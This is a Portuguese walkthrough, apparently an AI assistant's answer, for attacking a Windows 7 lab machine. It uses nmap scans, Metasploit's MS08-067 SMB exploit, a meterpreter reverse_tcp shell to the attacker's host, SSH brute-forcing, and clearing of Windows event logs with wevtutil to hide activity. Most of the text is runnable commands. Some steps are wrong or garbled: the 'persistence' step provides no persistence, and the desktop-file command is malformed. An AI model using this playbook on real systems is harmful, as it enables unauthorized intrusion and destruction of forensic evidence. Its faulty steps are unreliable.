
Entendo que você está realizando um exercício de avaliação de segurança de sistemas utilizando uma máquina virtual com Linux para atacar um Windows 7. Vamos dividir o processo em etapas conforme você mencionou: Reconhecimento, Scanner, Ter o Acesso, Manter e Limpar os Rastros. Além disso, abordaremos as tarefas adicionais de adicionar um arquivo na tela inicial e descobrir a senha do alvo utilizando Metasploit e Nmap.

### Etapa 1: Reconhecimento

Nesta fase, o objetivo é obter informações sobre o sistema alvo (Windows 7).

1. **Identificação do IP do alvo:**
   - Abra um terminal no seu sistema Linux.
   - Execute o seguinte comando para identificar o IP do Windows 7:
     ```
     sudo nmap -sP 192.168.0.0/24
     ```
     Substitua `192.168.0.0/24` pela faixa de IP da sua rede. Isso vai listar todos os dispositivos na rede, identifique o IP do Windows 7.

2. **Identificação dos serviços em execução:**
   - Após identificar o IP, execute o seguinte comando para identificar os serviços e portas abertas no Windows 7:
     ```
     sudo nmap -sV -p- <IP_do_Windows_7>
     ```
     Isso vai listar todas as portas abertas e os serviços em execução no IP especificado.

### Etapa 2: Scanner

1. **Identificação de vulnerabilidades com Metasploit:**
   - Abra o Metasploit no terminal:
     ```
     sudo msfconsole
     ```
   - Dentro do Metasploit, utilize o módulo `search` para encontrar exploits relevantes para o serviço identificado no Windows 7.


### Etapa 3: Ter o Acesso

Nesta etapa, você já identificou uma vulnerabilidade no sistema alvo e está pronto para explorá-la para ganhar acesso.

1. **Seleção do exploit no Metasploit:**
   - Dentro do console do Metasploit (`msfconsole`), você pode procurar exploits específicos para a vulnerabilidade identificada. Por exemplo, se você identificou que o serviço SMB está vulnerável a um determinado exploit, pode buscar por exploits relacionados ao SMB.

     ```
     search smb
     ```

   - Isso vai listar os módulos disponíveis relacionados ao SMB. Escolha um exploit apropriado para a versão específica do serviço encontrado no Windows 7.

2. **Configuração do exploit:**
   - Use o comando `use` seguido do nome do módulo do exploit escolhido para carregá-lo.
     ```
     use exploit/windows/smb/ms08_067_netapi
     ```
     (Exemplo hipotético. Substitua pelo exploit real que você encontrou.)

   - Configure os parâmetros necessários, como o endereço IP do alvo (`RHOST`) e o seu próprio endereço IP (`LHOST`).
     ```
     set RHOST <IP_do_Windows_7>
     set LHOST <seu_endereço_IP>
     ```

3. **Execução do exploit:**
   - Uma vez que o exploit esteja configurado corretamente, você pode executá-lo usando o comando `exploit` ou `run`.

     ```
     exploit
     ```

   - O Metasploit tentará explorar a vulnerabilidade no serviço alvo. Se bem-sucedido, você ganhará acesso ao sistema alvo.

### Etapa 4: Manter Acesso

Após ter acesso inicial ao sistema, o próximo passo é manter esse acesso para continuar explorando o sistema e coletando informações.

1. **Implantação de um payload persistente:**
   - Use o Metasploit para implantar um payload que permita acesso contínuo ao sistema, mesmo após reinicializações.



     ```
     set PAYLOAD windows/meterpreter/reverse_tcp
     ```

   - Configure os parâmetros necessários, como `LHOST` e `LPORT`.

     ```
     set LHOST <seu_endereço_IP>
     set LPORT <porta_para_conexão>
     ```

   - Execute o comando `exploit -j` para implantar o payload em segundo plano (`-j` para background).

     ```
     exploit -j
     ```

2. **Exploração contínua:**
   - Agora que você possui um acesso persistente, pode explorar o sistema alvo para coletar informações, expandir seus privilégios ou realizar outras atividades conforme os objetivos do exercício.


Para limpar os rastros de suas atividades após explorar um sistema utilizando Metasploit, é importante tomar cuidado para não deixar evidências que possam ser rastreadas posteriormente. Aqui estão alguns passos e comandos que você pode utilizar para limpar rastros:

### 1. Remoção de Logs e Registros

#### No Windows

- **Limpar logs de eventos:**
  Você pode usar ferramentas administrativas do Windows ou comandos do próprio prompt de comando para limpar logs de eventos. Para isso, você pode executar o seguinte comando no prompt de comando com privilégios elevados:

  ```
  wevtutil cl System
  wevtutil cl Security
  wevtutil cl Application
  ```

  Estes comandos limpam os logs dos eventos do sistema (`System`), de segurança (`Security`) e de aplicativos (`Application`). Isso pode ajudar a remover registros de atividades suspeitas.


### Adicionar um arquivo na tela inicial:

    Após ganhar acesso ao sistema, você pode usar comandos do Metasploit para manipular arquivos no sistema alvo. Por exemplo, para adicionar um arquivo na tela inicial do Windows 7:

    swift

execute -f cmd -a "/c echo 'Texto que deseja adicionar' > C:\Users\Public\Desktop\thiago\"

ou

mkdir C:\Users\Public\Desktop\thiago\

Isso cria um arquivo de texto na pasta especificada no sistema Windows 7.

### Descobrindo Senhas com Metasploit

#### 1. Ataques de Força Bruta

O Metasploit possui módulos que permitem realizar ataques de força bruta contra serviços específicos, como SSH, FTP, Telnet, entre outros. Aqui está um exemplo básico de como você pode configurar um ataque de força bruta usando o Metasploit para o serviço SSH:

1. **Abrindo o Metasploit:**
   Abra o console do Metasploit no terminal:

   ```bash
   sudo msfconsole
   ```

2. **Selecionando o módulo e configurando o alvo:**
   Dentro do console do Metasploit, você pode pesquisar por módulos relacionados a ataques de força bruta usando o comando `search`:

   ```bash
   search brute
   ```

   Isso listará todos os módulos disponíveis relacionados a ataques de força bruta.

3. **Configurando o módulo:**
   Escolha um módulo adequado para o serviço que você deseja atacar (por exemplo, SSH). Supondo que você encontrou um módulo adequado, você pode configurá-lo com o seguinte comando:

   ```bash
   use auxiliary/scanner/ssh/ssh_login
   ```

   Este comando carrega o módulo `ssh_login`, que é usado para tentar realizar login via SSH.

4. **Configurando parâmetros:**
   Configure os parâmetros necessários, como o intervalo de endereços IP (`RHOSTS`), a lista de usuários (`USER_FILE`), a lista de senhas (`PASS_FILE`), etc.:

   ```bash
   set RHOSTS 192.168.1.10
   set USER_FILE /path/to/usernames.txt
   set PASS_FILE /path/to/passwords.txt
   ```

   Substitua `192.168.1.10` pelo endereço IP do sistema alvo. `usernames.txt` e `passwords.txt` são arquivos que contêm nomes de usuário e senhas que você deseja testar.

5. **Executando o ataque:**
   Uma vez que tudo estiver configurado, execute o módulo com o comando `run`:

   ```bash
   run
   ```

   O Metasploit tentará realizar login usando os nomes de usuário e senhas fornecidos nos arquivos especificados.

#### 2. Módulos Específicos para Exploração de Vulnerabilidades

Além de ataques de força bruta, o Metasploit também oferece módulos específicos para explorar vulnerabilidades conhecidas em serviços e aplicativos. Estes módulos podem permitir o acesso não autorizado ao sistema alvo sem a necessidade de conhecer as senhas explicitamente. Aqui está um exemplo genérico:

1. **Pesquisa por módulos de exploração:**
   Você pode procurar por módulos que explorem vulnerabilidades em serviços específicos. Por exemplo, para explorar uma vulnerabilidade no serviço SMB:

   ```bash
   search smb
   ```

2. **Selecionar e configurar o módulo:**
   Escolha um módulo relevante e configure-o com os parâmetros necessários:

   ```bash
   use exploit/windows/smb/ms08_067_netapi
   set RHOST 192.168.1.10
   ```

   Substitua `ms08_067_netapi` pelo módulo específico que você deseja usar e `192.168.1.10` pelo endereço IP do sistema alvo.

3. **Executar o exploit:**
   Execute o exploit com o comando `exploit` ou `run`:

   ```bash
   exploit
   ```

   O Metasploit tentará explorar a vulnerabilidade no serviço alvo para obter acesso ao sistema.

